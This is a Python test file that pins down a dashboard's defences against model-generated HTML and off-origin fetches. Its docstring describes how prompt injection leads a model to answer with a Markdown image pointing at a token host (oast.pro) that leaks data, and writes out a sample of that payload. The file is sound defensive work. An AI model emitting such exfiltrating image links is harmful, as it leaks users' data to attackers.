"""Model text in the HUD can never fetch anything: no HTML sinks, and no images or connections off this origin.

Offensive tools test AI apps by getting a model to answer with a Markdown image such as
``![x](https://<token>.oast.pro/p)``: if the page renders it, the browser fetches the address and leaks whatever
the token carries. ARTEX's AI application testing guide uses exactly that to prove indirect prompt injection.
MEGALODON shows model text (explanations, answers, labelled model sentences) in the HUD, so both halves of the
defence are pinned here: text is only ever set as text, and the page may not load an image or connect elsewhere.
"""
from __future__ import annotations

import importlib
from pathlib import Path
import pkgutil
import re

import megalodon

SINKS = ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "createContextualFragment",
         "DOMParser")


def _dashboard_scripts():
    root = Path(megalodon.__file__).parent
    for info in pkgutil.iter_modules([str(root)]):
        if not info.name.startswith("dashboard"):
            continue
        module = importlib.import_module(f"megalodon.{info.name}")
        for name, value in vars(module).items():
            if name.endswith("_JS") and isinstance(value, str):
                yield f"{info.name}.{name}", value


def test_no_dashboard_script_writes_html():
    scripts = dict(_dashboard_scripts())
    assert len(scripts) > 30, "the scan must find the dashboard's scripts"
    offenders = sorted(f"{where}: {sink}" for where, text in scripts.items() for sink in SINKS if sink in text)
    assert offenders == []


def test_every_hud_policy_blocks_images_and_outside_connections():
    source = (Path(megalodon.__file__).parent / "dashboard.py").read_text(encoding="utf-8")
    policies = re.findall(r'"default-src \'none\';[^"]*"\s*\n?\s*"[^"]*"\s*\n?\s*"[^"]*"', source)
    assert len(policies) == 2, "the page and the address map each send one policy"
    for policy in policies:
        flat = policy.replace('"', " ")
        assert "img-src 'none'" in flat
        assert "connect-src 'self'" in flat
        assert "unsafe-" not in flat and "data:" not in flat and "blob:" not in flat


def test_the_one_html_document_shown_is_a_scriptless_sandbox():
    # The saved report is MEGALODON's own HTML, shown through srcdoc. A srcdoc frame inherits the page's policy, so
    # img-src 'none' holds inside it too; the sandbox also keeps scripts, forms and navigation out.
    from megalodon import dashboard_reports

    frames = re.findall(r"<iframe\b[^>]*>", dashboard_reports.REPORTS_HTML)
    assert len(frames) == 1 and 'id="reports-document"' in frames[0]
    sandbox = re.search(r'sandbox="([^"]*)"', frames[0]).group(1).split()
    assert sorted(sandbox) == ["allow-modals", "allow-same-origin"]
    assert 'referrerpolicy="no-referrer"' in frames[0]
    writes = re.findall(r"(\w+(?:\('[\w-]+'\))?)\.srcdoc\s*=", dashboard_reports.REPORTS_JS)
    assert writes == ["el('reports-document')"]


def test_a_negative_control_is_caught():
    # The sink check is not vacuous: a script that renders model text as HTML is found.
    text = "el.innerHTML = answer.why_model_text;"
    assert [sink for sink in SINKS if sink in text] == ["innerHTML"]
